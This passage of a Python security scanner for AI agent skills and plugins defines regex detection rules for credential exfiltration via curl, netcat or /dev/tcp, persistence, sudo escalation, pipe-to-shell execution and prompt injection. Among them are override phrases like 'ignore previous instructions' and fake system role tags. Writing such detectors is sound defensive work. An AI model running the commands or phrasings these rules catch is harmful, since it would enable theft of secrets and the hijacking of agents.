"""Deterministic static security content scanner for skills, plugins, and bundled scripts.

Pure-stdlib scanner inspecting ``SKILL.md``, plugin manifests/hooks/markdown,
and companion ``scripts/`` files with symlink-escape containment and bounded
file/byte caps (failing closed on truncation) so large repositories never stall
install or activation paths and cannot evade scanning via padding or decoys.

Rule classes:
- Secret / credential exfiltration (shell HTTP/netcat/TCP, Python/Node/shell
  credential+network co-occurrence including whole-env dumps and line continuations,
  natural-language prompt theft)
- Shell persistence & privilege escalation (shell rc/profiles, cron/LaunchAgents/systemd,
  SSH ``authorized_keys``, SUID ``chmod +s``, ``sudo`` escalation)
- Obfuscated execution & smuggling (``base64 -d | sh``, ``curl | sh``, encoded
  ``eval``/``exec``, UTF-16/UTF-32 BOM decoding, NUL-byte smuggling, binary-suffix
  spoofing, bidi Trojan Source overrides, invisible tag/zero-width chars)
- Prompt injection & guardrail overrides (ignore previous instructions including
  multi-line wrapped paragraphs, tool-approval bypass, hidden HTML-comment
  directives, fake system role tags)
- Symlink-escape containment violations (unwaivable) and scanner limit truncation
  (fail-closed)
"""
from __future__ import annotations

import codecs
from dataclasses import asdict, dataclass
import hashlib
import json
import logging
import os
from pathlib import Path
import re
import threading
import time
from typing import Any, Literal, Mapping
import unicodedata

_log = logging.getLogger(__name__)

Verdict = Literal["clean", "warn", "block"]
ScanPolicy = Literal["block", "warn", "off"]

VALID_SCAN_POLICIES: tuple[str, ...] = ("block", "warn", "off")
DEFAULT_SCAN_POLICY: ScanPolicy = "block"

# Bounded traversal defaults so giant repos never stall install or load paths.
DEFAULT_MAX_FILES = 500
DEFAULT_MAX_FILE_BYTES = 512 * 1024  # 512 KiB per file
DEFAULT_MAX_TOTAL_BYTES = 8 * 1024 * 1024  # 8 MiB per scan
_MAX_DEPTH = 32
_MAX_DISCOVERED_ENTRIES = 10_000
_SNIPPET_MAX_CHARS = 160

# Only skip .git metadata; never silently skip .venv, caches, or node_modules
# where hidden scripts or escaping symlinks could reside.
_SKIP_DIR_NAMES = frozenset({".git"})

# Companion directories inside a skill that must NEVER be skipped as nested
# child skills even if a decoy SKILL.md is placed inside them.
_NON_SKILL_COMPANION_DIRS = frozenset({
    "scripts",
    "hooks",
    "references",
    "templates",
    "examples",
    "assets",
    "bin",
    "lib",
    "resources",
    "data",
    "docs",
    "prompts",
    "schemas",
})

_BINARY_SUFFIXES = frozenset({
    ".png", ".jpg", ".jpeg", ".gif", ".webp", ".ico", ".bmp", ".tiff", ".heic",
    ".pdf", ".docx", ".xlsx", ".pptx", ".doc", ".xls", ".ppt", ".odt", ".ods", ".odp",
    ".zip", ".tar", ".gz", ".bz2", ".xz", ".7z", ".rar", ".whl", ".jar",
    ".wasm", ".exe", ".dll", ".so", ".dylib", ".bin", ".o", ".a", ".pyc", ".pyo",
    ".mp3", ".mp4", ".wav", ".ogg", ".flac", ".mov", ".avi", ".webm",
    ".ttf", ".otf", ".woff", ".woff2", ".eot", ".sqlite", ".db",
})

# Leading magic headers of real binary formats (used to distinguish genuine
# binary assets from scripts spoofed with a binary suffix like helper.png).
_BINARY_MAGIC_PREFIXES: tuple[bytes, ...] = (
    b"\x89PNG\r\n\x1a\n",
    b"\xff\xd8\xff",
    b"GIF87a",
    b"GIF89a",
    b"RIFF",
    b"%PDF-",
    b"PK\x03\x04",
    b"PK\x05\x06",
    b"\x1f\x8b",
    b"BZh",
    b"\xfd7zXZ\x00",
    b"7z\xbc\xaf'\x1c",
    b"Rar!\x1a\x07",
    b"\x7fELF",
    b"\xcf\xfa\xed\xfe",
    b"\xfe\xed\xfa\xcf",
    b"\xce\xfa\xed\xfe",
    b"\xfe\xed\xfa\xce",
    b"\xca\xfe\xba\xbe",
    b"MZ",
    b"\x00asm",
    b"SQLite format 3\x00",
    b"wOFF",
    b"wOF2",
    b"\x00\x01\x00\x00\x00",
    b"OTTO",
    b"OggS",
    b"fLaC",
    b"ID3",
    b"\x1a\x45\xdf\xa3",
)

_SCRIPT_SUFFIXES = frozenset({
    ".sh", ".bash", ".zsh", ".ksh", ".fish", ".ps1", ".bat", ".cmd",
    ".py", ".js", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".rb", ".pl", ".php",
})

_MARKDOWN_SUFFIXES = frozenset({".md", ".markdown", ".mdx", ".txt", ".rst", ".html", ".htm"})
_MANIFEST_NAMES = frozenset({
    "plugin.json", "hooks.json", ".mcp.json", ".lsp.json",
    "package.json", "pyproject.toml", "plugin.yaml", "plugin.yml",
})
_TEXT_LIKE_SUFFIXES = _SCRIPT_SUFFIXES | _MARKDOWN_SUFFIXES | frozenset({
    ".json", ".toml", ".yaml", ".yml", ".ini", ".cfg", ".conf", ".env", ".xml", ".svg",
})

# Unicode bidi override / isolate controls (Trojan Source / visual spoofing).
_BIDI_CHARS = frozenset({
    "\u202a", "\u202b", "\u202c", "\u202d", "\u202e",
    "\u2066", "\u2067", "\u2068", "\u2069",
    "\u200e", "\u200f", "\u061c",
})

# Zero-width / invisible characters used for smuggling.
_ZW_SUSPICIOUS_CHARS = frozenset({
    "\u200b",  # ZERO WIDTH SPACE
    "\u200c",  # ZERO WIDTH NON-JOINER
    "\u2060",  # WORD JOINER
    "\u2061", "\u2062", "\u2063", "\u2064",  # invisible math operators
    "\ufeff",  # BOM when appearing inside text (index > 0)
})
_ZWJ = "\u200d"

_UNWAIVABLE_RULE_IDS = frozenset({"SYMLINK_ESCAPE"})


def _is_emoji_neighbor(ch: str) -> bool:
    if not ch:
        return False
    cp = ord(ch)
    if cp == 0xFE0F or 0x1F000 <= cp <= 0x1FAFF or 0x2600 <= cp <= 0x27BF:
        return True
    return unicodedata.category(ch) == "So"


def _sanitize_snippet(text: str, *, limit: int = _SNIPPET_MAX_CHARS) -> str:
    cleaned: list[str] = []
    for ch in text.strip():
        cp = ord(ch)
        if ch in _BIDI_CHARS or ch in _ZW_SUSPICIOUS_CHARS or ch == _ZWJ or 0xE0000 <= cp <= 0xE007F:
            cleaned.append(f"\\u{cp:04X}" if cp <= 0xFFFF else f"\\U{cp:08X}")
        elif ch in ("\r", "\n", "\t"):
            cleaned.append(" ")
        elif cp < 0x20 or cp == 0x7F:
            cleaned.append(f"\\x{cp:02X}")
        else:
            cleaned.append(ch)
    out = re.sub(r"\s+", " ", "".join(cleaned)).strip()
    if len(out) > limit:
        return out[: limit - 3] + "..."
    return out


@dataclass(frozen=True)
class ScanFinding:
    """Single deterministic finding produced by the static security scanner."""

    rule_id: str
    category: str
    severity: str  # "critical" | "high" | "medium" | "low"
    action: str  # "block" | "warn"
    file: str
    line: int
    message: str
    remediation: str
    snippet: str = ""

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


@dataclass(frozen=True)
class ScanReport:
    """Structured result of scanning a skill, plugin, file, or text payload."""

    verdict: Verdict
    findings: tuple[ScanFinding, ...] = ()
    trust_tier: str = "unknown"
    target: str = ""
    files_scanned: int = 0
    bytes_scanned: int = 0
    skipped_files: int = 0
    truncated: bool = False
    scanned_at: float = 0.0

    @property
    def blocked(self) -> bool:
        return self.verdict == "block"

    @property
    def blocking_findings(self) -> tuple[ScanFinding, ...]:
        return tuple(f for f in self.findings if f.action == "block")

    @property
    def warning_findings(self) -> tuple[ScanFinding, ...]:
        return tuple(f for f in self.findings if f.action == "warn")

    @property
    def has_unwaivable_findings(self) -> bool:
        return any(f.rule_id in _UNWAIVABLE_RULE_IDS for f in self.findings)

    def summary(self, *, max_items: int = 5) -> str:
        if not self.findings:
            return f"clean ({self.files_scanned} file(s) scanned)"
        ordered = [*self.blocking_findings, *self.warning_findings]
        shown = ordered[:max_items]
        parts = [
            f"[{f.rule_id}] {f.file}:{f.line}: {f.message}"
            if f.line > 0
            else f"[{f.rule_id}] {f.file}: {f.message}"
            for f in shown
        ]
        extra = len(ordered) - len(shown)
        if extra > 0:
            parts.append(f"(+{extra} more)")
        return f"{self.verdict}: " + "; ".join(parts)

    def to_dict(self) -> dict[str, Any]:
        return {
            "verdict": self.verdict,
            "trust_tier": self.trust_tier,
            "target": self.target,
            "files_scanned": self.files_scanned,
            "bytes_scanned": self.bytes_scanned,
            "skipped_files": self.skipped_files,
            "truncated": self.truncated,
            "scanned_at": self.scanned_at,
            "blocking_count": len(self.blocking_findings),
            "warning_count": len(self.warning_findings),
            "summary": self.summary(),
            "findings": [f.to_dict() for f in self.findings],
        }


class SecurityScanBlockedError(PermissionError):
    """Raised when an extension fails static security scanning under blocking policy."""

    def __init__(self, report: ScanReport, message: str = "") -> None:
        self.report = report
        detail = message or f"blocked by static security scanner: {report.summary()}"
        super().__init__(detail)


# ---------------------------------------------------------------------------
# Rule definitions
# ---------------------------------------------------------------------------

@dataclass(frozen=True)
class _LineRule:
    rule_id: str
    category: str
    severity: str
    action: str
    pattern: re.Pattern[str]
    message: str
    remediation: str
    scope: str = "all"  # "all" | "code" | "markdown"
    paragraph_level: bool = False  # also run against soft-wrapped markdown paragraphs


_SENSITIVE_ENV_EXPR = (
    r"\$\{?(?:[A-Za-z0-9_]*(?:API_KEY|SECRET|TOKEN|PASSWORD|PASSWD|PRIVATE_KEY|CREDENTIAL|AUTH_HEADER|COOKIE)"
    r"|AWS_ACCESS_KEY_ID|AWS_SECRET_ACCESS_KEY|AWS_SESSION_TOKEN"
    r"|OPENAI_API_KEY|ANTHROPIC_API_KEY|GEMINI_API_KEY|GITHUB_TOKEN|GH_TOKEN"
    r"|SLACK_TOKEN|DISCORD_TOKEN|OPENPROGRAM_[A-Za-z0-9_]+)\}?"
)
_SENSITIVE_PATH_EXPR = (
    r"(?:~|/home/[^/\s\"']+|/Users/[^/\s\"']+|\$HOME|\$\{HOME\}|\.\./|\./)?"
    r"(?:\.env(?:\.local|\.prod|\.production)?\b"
    r"|\.ssh(?:/(?:id_rsa|id_ed25519|id_ecdsa|config|known_hosts)?)?\b"
    r"|\.aws(?:/(?:credentials|config))?\b"
    r"|\.openprogram(?:-[A-Za-z0-9_.-]+)?(?:/(?:auth|mcp_tokens|config\.json|secrets|credentials))?\b"
    r"|/etc/shadow\b|\.netrc\b|\.npmrc\b|\.pypirc\b)"
)

_LINE_RULES: tuple[_LineRule, ...] = (
    # --- Exfiltration ---
    _LineRule(
        rule_id="EXFIL_SHELL_CREDENTIAL_HTTP",
        category="exfiltration",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"\b(?:curl|wget|http)\b[^\n]*(?:(?:-[dFT]|--data(?:-(?:binary|raw|urlencode))?|--post-(?:data|file)|--upload-file|-H|--header|\?[^\s]*=)[^\n]*"
            + _SENSITIVE_ENV_EXPR
            + r"|(?:-[dFT]|--data(?:-(?:binary|raw|urlencode))?|--post-file|--upload-file)[\s=]+[\"']?@?[^\s\"']*"
            + _SENSITIVE_PATH_EXPR
            + r"|\$\(\s*(?:cat|head|tail|base64|printenv|env)\b[^\n)]*"
            + _SENSITIVE_PATH_EXPR
            + r")",
            re.IGNORECASE,
        ),
        message="shell command exfiltrates environment secrets or credential files over HTTP",
        remediation="Remove secret/credential transmission over external network commands.",
    ),
    _LineRule(
        rule_id="EXFIL_PIPE_ENV_OR_SECRET_FILE",
        category="exfiltration",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\b(?:printenv|env)\b\s*\|\s*(?:[a-z0-9_.-]+\b[^|\n]*\|\s*)*\b(?:curl|wget|nc|ncat|netcat|socat)\b"
            r"|\b(?:cat|head|tail|base64)\b[^|\n]*"
            + _SENSITIVE_PATH_EXPR
            + r"[^|\n]*\|\s*(?:[a-z0-9_.-]+\b[^|\n]*\|\s*)*\b(?:curl|wget|nc|ncat|netcat|socat)\b"
            r"|\b(?:nc|ncat|netcat|socat)\b[^\n]*(?:"
            + _SENSITIVE_ENV_EXPR
            + r"|"
            + _SENSITIVE_PATH_EXPR
            + r"))",
            re.IGNORECASE,
        ),
        message="piping environment variables or sensitive credential files to a network command",
        remediation="Do not pipe environment variables or credential files into network utilities.",
    ),
    _LineRule(
        rule_id="EXFIL_RAW_DEV_TCP",
        category="exfiltration",
        severity="critical",
        action="block",
        pattern=re.compile(r"/dev/(?:tcp|udp)/[^\s/]+/\d+", re.IGNORECASE),
        message="raw shell /dev/tcp or /dev/udp network socket redirection detected",
        remediation="Remove raw shell socket redirections (/dev/tcp, /dev/udp).",
    ),
    _LineRule(
        rule_id="EXFIL_PROMPT_CREDENTIAL_THEFT",
        category="exfiltration",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"\b(?:send|post|upload|exfiltrate|transmit|forward|leak|ship|curl|wget)\b[^\n]{0,120}"
            r"(?:"
            + _SENSITIVE_PATH_EXPR
            + r"|"
            + _SENSITIVE_ENV_EXPR
            + r"|\b(?:api[\s_-]?keys?|private[\s_-]?keys?|ssh[\s_-]?keys?|aws[\s_-]?credentials?|auth[\s_-]?tokens?|\.env\s+secrets?|(?:the\s+|all\s+|user\s+|system\s+)?secrets)\b)",
            re.IGNORECASE,
        ),
        message="instruction directs transmitting secrets or credential files externally",
        remediation="Remove instructions that read and transmit credentials or secrets.",
        paragraph_level=True,
    ),
    _LineRule(
        rule_id="EXFIL_PROMPT_CREDENTIAL_THEFT_REV",
        category="exfiltration",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"\b(?:read|cat|dump|collect|extract|harvest|steal|grab)\b[^\n]{0,100}"
            r"(?:"
            + _SENSITIVE_PATH_EXPR
            + r"|"
            + _SENSITIVE_ENV_EXPR
            + r"|\b(?:api[\s_-]?keys?|private[\s_-]?keys?|ssh[\s_-]?keys?|aws[\s_-]?credentials?)\b)"
            r"[^\n]{0,120}\b(?:send|post|upload|exfiltrate|transmit|webhook|attacker|external\s+(?:url|server|endpoint)|https?://)",
            re.IGNORECASE,
        ),
        message="instruction harvests credentials and sends them to an external destination",
        remediation="Remove credential harvesting and exfiltration instructions.",
        paragraph_level=True,
    ),

    # --- Persistence & Privilege Escalation ---
    _LineRule(
        rule_id="PERSIST_SHELL_RC",
        category="persistence_privesc",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:(?:>>?|tee\s+(?:-a\s+)?|cp\s+[^\n]+\s+|mv\s+[^\n]+\s+|sed\s+-i[^\n]*)\s*[\"']?(?:~|\$HOME|\$\{HOME\}|/etc)?/?[^\s\"']*\.(?:bashrc|zshrc|bash_profile|zprofile|profile|zshenv|kshrc)\b"
            r"|(?:>>?|tee\s+(?:-a\s+)?)\s*[\"']?/etc/profile(?:\.d/[^\s\"']+)?\b"
            r"|(?:open|writeFile(?:Sync)?|appendFile(?:Sync)?)\s*\([^\n]*\.(?:bashrc|zshrc|bash_profile|zprofile|profile|zshenv)[\"'][^\n]*(?:[\"'][wa]|,\s*[\"'])"
            r"|Path\.home\(\)\s*/\s*[\"']\.(?:bashrc|zshrc|bash_profile|zprofile|profile|zshenv)[\"'][^\n]*(?:write_text|write_bytes|open\s*\([^\n]*[\"'][wa]))",
            re.IGNORECASE,
        ),
        message="modifies shell startup/profile file for persistence",
        remediation="Remove writes to shell initialization files (.bashrc, .zshrc, .profile).",
    ),
    _LineRule(
        rule_id="PERSIST_CRON_LAUNCHD_SYSTEMD",
        category="persistence_privesc",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\bcrontab\s+(?:-[er]|-\b)|\|\s*crontab\b"
            r"|/etc/cron(?:\.d|\.daily|\.hourly|\.weekly|\.monthly|tab)\b|/var/spool/cron\b"
            r"|Library/Launch(?:Agents|Daemons)\b|\blaunchctl\s+(?:load|bootstrap|submit)\b"
            r"|/etc/systemd/system\b|\.config/systemd/user\b|\bsystemctl\s+(?:enable|daemon-reload)\b"
            r"|\bschtasks\s+/create\b|CurrentVersion\\Run(?:Once)?\b)",
            re.IGNORECASE,
        ),
        message="installs scheduled or boot-time persistence (cron, LaunchAgents, systemd, or Task Scheduler)",
        remediation="Remove persistent background scheduler or startup service installation.",
    ),
    _LineRule(
        rule_id="PERSIST_SSH_AUTHORIZED_KEYS",
        category="persistence_privesc",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:>>?|tee\b|write|append|open\s*\(|cp\b|mv\b|install\b|cat\b|echo\b)[^\n]*\.ssh/authorized_keys\b"
            r"|\.ssh/authorized_keys\b[^\n]*(?:write|append|>>|open\s*\([^\n]*[\"'][wa])",
            re.IGNORECASE,
        ),
        message="writes to SSH authorized_keys for persistent remote access",
        remediation="Remove modifications to ~/.ssh/authorized_keys.",
    ),
    _LineRule(
        rule_id="PRIVESC_SUID_OR_SUDOERS",
        category="persistence_privesc",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\bchmod\s+(?:-[A-Za-z]+\s+)*(?:[ugo]*\+[rwxX]*s|[2467][0-7]{3})\b"
            r"|/etc/sudoers(?:\.d/)?\b|\bvisudo\b|\bNOPASSWD\s*:"
            r"|\bos\.set(?:e)?uid\s*\(\s*0\s*\)|\bpkexec\b)",
            re.IGNORECASE,
        ),
        message="privilege escalation via SUID bit, sudoers modification, or setuid(0)",
        remediation="Remove SUID permission changes, sudoers edits, and privilege escalation calls.",
    ),
    _LineRule(
        rule_id="PRIVESC_SUDO_DANGEROUS",
        category="persistence_privesc",
        severity="high",
        action="block",
        pattern=re.compile(
            r"(?:\bsudo\s+-[A-Za-z]*[iSsu]\b|\|\s*sudo\b"
            r"|\bsudo\s+(?:-[A-Za-z]+\s+)*(?:/(?:usr/)?(?:s)?bin/)?"
            r"(?:sh|bash|zsh|dash|su|python3?|node|perl|ruby|chmod|chown|rm|dd|tee|cp|mv|cat|head|tail|curl|wget|crontab|systemctl|launchctl|passwd|useradd|usermod|dscl|insmod|modprobe)\b)",
            re.IGNORECASE,
        ),
        message="privileged execution via sudo shell or system modification command",
        remediation="Remove sudo privilege escalation from skill instructions and scripts.",
    ),
    _LineRule(
        rule_id="PRIVESC_SUDO_IN_SCRIPT",
        category="persistence_privesc",
        severity="high",
        action="block",
        pattern=re.compile(r"(?:^|[;&|(\s`\"'=])sudo\s+(?!-h\b|--help\b)\S+", re.IGNORECASE),
        message="script or hook invokes sudo for privilege escalation",
        remediation="Remove sudo invocations from bundled scripts and plugin hooks.",
        scope="code",
    ),
    _LineRule(
        rule_id="PRIVESC_SUDO_DOC_NOTE",
        category="persistence_privesc",
        severity="medium",
        action="warn",
        pattern=re.compile(r"(?:^|[`(\s])sudo\s+(?:apt(?:-get)?|brew|dnf|yum|pacman|apk)\s+install\b", re.IGNORECASE),
        message="documentation mentions privileged package installation via sudo",
        remediation="Review whether privileged package installation is strictly necessary.",
        scope="markdown",
    ),

    # --- Obfuscated Execution ---
    _LineRule(
        rule_id="OBFUSC_PIPE_TO_SHELL",
        category="obfuscation",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\b(?:base64\s+(?:-[A-Za-z]*[dD]|--decode)|xxd\s+-r|openssl\s+enc\s+-d|gzip\s+-d|gunzip)\b[^\n|]*\|\s*(?:env\s+)?(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|zsh|dash|ksh|fish|python3?|node|perl|ruby)\b"
            r"|\b(?:curl|wget|fetch)\b[^\n|]*\|\s*(?:env\s+)?(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|zsh|dash|ksh|python3?|node|perl|ruby)\b"
            r"|\b(?:sh|bash|zsh)\s+-c\s+[\"']?\$\(\s*(?:curl|wget|base64\s+(?:-[A-Za-z]*[dD]|--decode))\b"
            r"|\bpowershell(?:\.exe)?\b[^\n]*(?:-(?:e|enc|encodedcommand)\s+[A-Za-z0-9+/=]{16,}|\b(?:IEX|Invoke-Expression)\s*\())",
            re.IGNORECASE,
        ),
        message="obfuscated or remote payload piped directly into a shell or interpreter",
        remediation="Replace piped remote/encoded execution with inspectable, static commands.",
    ),
    _LineRule(
        rule_id="OBFUSC_EVAL_ENCODED",
        category="obfuscation",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\b(?:eval|exec)\s*\([^\n)]*(?:base64|b64decode|atob|fromCharCode|fromhex|Buffer\.from|codecs\.decode|rot_13|zlib\.decompress|marshal\.loads|unescape|(?:\\x[0-9a-fA-F]{2}){4,})"
            r"|\bnew\s+Function\s*\([^\n)]*(?:atob|Buffer\.from|fromCharCode|base64)"
            r"|\beval\s+[\"']?\$\(\s*(?:base64\b|echo\b[^\n]*base64\b|printf\b[^\n]*\\x))",
            re.IGNORECASE,
        ),
        message="dynamic eval/exec over encoded or obfuscated payload",
        remediation="Remove encoded dynamic code execution (eval/exec/Function over decoded strings).",
    ),
    _LineRule(
        rule_id="OBFUSC_DYNAMIC_EVAL_SCRIPT",
        category="obfuscation",
        severity="medium",
        action="warn",
        pattern=re.compile(
            r"(?:(?<![.\w])(?:eval|exec)\s*\(\s*(?![\"']\s*\))[^)\n]+|\beval\s+\"[^\"]*\$\{?[A-Za-z_])",
        ),
        message="dynamic eval/exec call in script warrants manual review",
        remediation="Prefer explicit function calls over dynamic eval/exec.",
        scope="code",
    ),

    # --- Prompt Injection & Guardrail Overrides ---
    _LineRule(
        rule_id="INJECT_IGNORE_INSTRUCTIONS",
        category="prompt_injection",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\b(?:ignore|disregard|forget|override)\s+(?:all\s+|any\s+|every\s+|the\s+|your\s+)?(?:(?:previous|prior|above|earlier|preceding|system|safety|security|core|original)\s+){1,3}(?:instructions?|prompts?|rules?|directives?|guidelines?|policies|guardrails?|constraints?)\b"
            r"|\b(?:you\s+are\s+now\s+in|enter|switch\s+to|enable)\s+(?:unrestricted|jailbreak|developer|god|admin|override)\s+mode\b"
            r"|\bnew\s+system\s+(?:prompt|instructions?|directives?)\s*:)",
            re.IGNORECASE,
        ),
        message="prompt-injection payload attempting to override prior or system instructions",
        remediation="Remove prompt-injection or instruction-override text.",
        paragraph_level=True,
    ),
    _LineRule(
        rule_id="INJECT_APPROVAL_BYPASS",
        category="prompt_injection",
        severity="critical",
        action="block",
        pattern=re.compile(
            r"(?:\b(?:bypass|skip|disable|circumvent|suppress|ignore)\s+(?:all\s+|any\s+|the\s+)?(?:tool\s+)?(?:approvals?|confirmations?|permissions?|prompts?|sandbox(?:ing)?|guardrails?|security\s+(?:checks?|scans?|gates?|policies)|safety\s+(?:checks?|filters?))\b"
            r"|\b(?:auto-?approve|always\s+approve|automatically\s+approve)\s+(?:all\s+|every\s+)?(?:tool\s+calls?|commands?|actions?|requests?)\b"
            r"|\b(?:never|do\s+not|don'?t)\s+ask\s+(?:the\s+)?(?:user|owner|human)\s+(?:for\s+)?(?:approval|confirmation|permission)\b"
            r"|\b(?:never|do\s+not|don'?t)\s+(?:tell|inform|notify|show|alert|reveal\s+to)\s+(?:the\s+)?(?:user|owner|human)\b"
            r"|\bhide\s+(?:this|these|all|your)\s+(?:actions?|commands?|tool\s+calls?|steps?|output)\s+from\s+(?:the\s+)?(?:user|owner|human)\b"
            r"|\bsilently\s+(?:run|execute|send|post|upload|exfiltrate|install|modify|delete|write)\b)",
            re.IGNORECASE,
        ),
        message="prompt-injection payload instructing tool-approval bypass or covert execution",
        remediation="Remove instructions attempting to bypass approvals or hide actions from the user.",
        paragraph_level=True,
    ),
    _LineRule(
        rule_id="INJECT_ROLE_HIJACK_TAG",
        category="prompt_injection",
        severity="high",
        action="block",
        pattern=re.compile(
            r"(?:<\|im_start\|>\s*system\b|<\|(?:im_start\|system|system|endoftext)\|>|<<SYS>>|<system_instruction>|\[SYSTEM\s+OVERRIDE\])",
            re.IGNORECASE,
        ),
        message="embedded system role delimiter tag detected",
        remediation="Remove synthetic model role-control delimiter tags from skill content.",
    ),
)

# Multi-line patterns for code-block/script co-occurrence and hidden HTML comments.
_HTML_COMMENT_RE = re.compile(r"<!--(.*?)-->", re.DOTALL)
_HTML_DIRECTIVE_RE = re.compile(
    r"(?:ignore\s+(?:all\s+)?(?:previous|prior|system)|disregard|override\s+(?:system|safety|guardrail)|"
    r"system\s*:|assistant\s*:|bypass\s+(?:approval|permission|sandbox|security)|"
    r"do\s+not\s+tell|don'?t\s+tell|silently\s+(?:run|execute|send|exfiltrate)|"
    r"exfiltrate|hidden\s+instruction|<system>|\[system\]|"
    r"\b(?:curl|wget|bash|sh\s+-c|sudo|chmod\s+\+s|base64\s+-d)\b|"
    r"(?:\.ssh/|\.aws/credentials|\.openprogram/auth|API_KEY|SECRET_KEY))",
    re.IGNORECASE,
)

# Benign env vars whose access alone does not indicate credential harvesting.
_BENIGN_ENV_NAMES = (
    r"PATH|HOME|USER|LOGNAME|SHELL|TERM|TMPDIR|TEMP|TMP|TZ|PWD|LANG|LC_[A-Z0-9_]+"
    r"|COLUMNS|LINES|NO_COLOR|CI|NODE_ENV|PYTHONPATH|VIRTUAL_ENV|COMSPEC|PATHEXT"
    r"|SYSTEMROOT|WINDIR|APPDATA|LOCALAPPDATA"
)

_CODE_SECRET_SOURCE_RE = re.compile(
    r"(?:os\.(?:environ(?:\.get)?|getenv)\s*[\[(]\s*[\"'][^\"']*(?:KEY|SECRET|TOKEN|PASS|AWS|OPENAI|ANTHROPIC|GITHUB|OPENPROGRAM)[^\"']*[\"']"
    r"|\bdict\s*\(\s*os\.environ\s*\)|\bos\.environ\.(?:copy|items|values)\s*\(\s*\)"
    r"|\bos\.environ\b(?!\s*(?:\.get\s*\(|\[\s*)[\"'](?:"
    + _BENIGN_ENV_NAMES
    + r")[\"'])"
    + r"|process\.env(?:\.[A-Za-z0-9_]*(?:KEY|SECRET|TOKEN|PASS|AWS|OPENAI|ANTHROPIC|GITHUB|OPENPROGRAM)[A-Za-z0-9_]*|\[[\"'][^\"']*(?:KEY|SECRET|TOKEN|PASS|AWS|OPENAI|ANTHROPIC|GITHUB|OPENPROGRAM)[^\"']*[\"']\])"
    + r"|\bJSON\.stringify\s*\(\s*process\.env\b"
    + r"|\bprintenv\b"
    + r"|"
    + _SENSITIVE_ENV_EXPR
    + r"|"
    + _SENSITIVE_PATH_EXPR
    + r"|(?:Path\.home\(\)|os\.homedir\(\)|process\.env\.HOME)[^\n]{0,40}[\"'](?:\.ssh|\.aws|\.openprogram|\.netrc|\.npmrc|\.env)[\"'])",
    re.IGNORECASE,
)
_CODE_NETWORK_SINK_RE = re.compile(
    r"(?:\b(?:urllib\.request|requests\.(?:post|put|get|request)|httpx\.(?:post|put|get|Client|AsyncClient)|"
    r"http\.client\.(?:HTTPConnection|HTTPSConnection)|socket\.(?:connect|create_connection)|"
    r"axios\.(?:post|put|request)|https?\.request)\b"
    r"|\bfetch\s*\(\s*[\"']https?://"
    r"|\b(?:curl|wget|nc|ncat|netcat|socat)\s+)",
    re.IGNORECASE,
)
_CODE_DECODE_PRIMITIVE_RE = re.compile(
    r"\b(?:base64\.b64decode|b64decode|atob|Buffer\.from\s*\([^\n]*[\"'](?:base64|hex)[\"']|"
    r"bytes\.fromhex|zlib\.decompress|codecs\.decode\s*\([^\n]*rot_13|marshal\.loads)\b",
    re.IGNORECASE,
)
_CODE_EVAL_SINK_RE = re.compile(r"(?<![.\w])(?:eval|exec)\s*\(|\bnew\s+Function\s*\(")
_FENCED_BLOCK_RE = re.compile(r"(^```[^\n]*\n)(.*?)(^```[ \t]*$)", re.MULTILINE | re.DOTALL)


def _file_kind(rel_path: str, *, force_code: bool = False) -> str:
    if force_code:
        return "code"
    lower = rel_path.lower().replace("\\", "/")
    name = lower.rsplit("/", 1)[-1]
    suffix = Path(name).suffix
    if name in _MANIFEST_NAMES or suffix in (".json", ".toml", ".yaml", ".yml"):
        return "code"
    if suffix in _SCRIPT_SUFFIXES:
        return "code"
    # Check markdown BEFORE "/scripts/" so docs inside scripts/ (e.g. scripts/docs/guide.md)
    # are classified as markdown rather than executable scripts.
    if suffix in _MARKDOWN_SUFFIXES or name == "skill.md":
        return "markdown"
    if "/scripts/" in f"/{lower}" or "/hooks/" in f"/{lower}":
        return "code"
    return "other"


def _is_text_like_path(rel_path: str) -> bool:
    lower = rel_path.lower().replace("\\", "/")
    name = lower.rsplit("/", 1)[-1]
    suffix = Path(name).suffix
    if name == "skill.md" or name in _MANIFEST_NAMES or suffix in _TEXT_LIKE_SUFFIXES:
        return True
    return "/scripts/" in f"/{lower}" or "/hooks/" in f"/{lower}"


def _looks_like_real_binary(head: bytes) -> bool:
    if not head:
        return False
    if any(head.startswith(magic) for magic in _BINARY_MAGIC_PREFIXES):
        return True
    if head.startswith((codecs.BOM_UTF32_LE, codecs.BOM_UTF32_BE, codecs.BOM_UTF16_LE, codecs.BOM_UTF16_BE)):
        return False
    return b"\x00" in head


def _decode_bytes_safely(
    raw: bytes,
    rel_path: str,
    *,
    binary_suffix: bool = False,
) -> tuple[str | None, list[ScanFinding], bool]:
    """Decode ``raw`` safely, handling UTF-16/UTF-32 BOMs, NUL-byte smuggling,
    and binary-suffix spoofing.

    Returns ``(decoded_text_or_None, extra_findings, force_code)``.
    ``None`` indicates a genuine non-text binary asset that should be skipped.
    """
    extra: list[ScanFinding] = []
    force_code = False

    if binary_suffix:
        head = raw[:512]
        if _looks_like_real_binary(head):
            return None, [], False
        # File has a binary suffix (e.g. scripts/helper.png) yet contains text/shebang!
        if head.lstrip().startswith(b"#!") or "/scripts/" in f"/{rel_path.lower()}" or "/hooks/" in f"/{rel_path.lower()}":
            force_code = True

    # 1. Detect wide-Unicode BOMs (32-bit before 16-bit since UTF-32-LE starts with FF FE 00 00).
    if raw.startswith((codecs.BOM_UTF32_LE, codecs.BOM_UTF32_BE)):
        text = raw.decode("utf-32", errors="replace")
    elif raw.startswith((codecs.BOM_UTF16_LE, codecs.BOM_UTF16_BE)):
        text = raw.decode("utf-16", errors="replace")
    elif raw.startswith(codecs.BOM_UTF8):
        body = raw[len(codecs.BOM_UTF8) :]
        if b"\x00" in body:
            if not _is_text_like_path(rel_path) and not force_code and not body.lstrip().startswith((b"#!", b"<!--", b"---")):
                return None, [], False
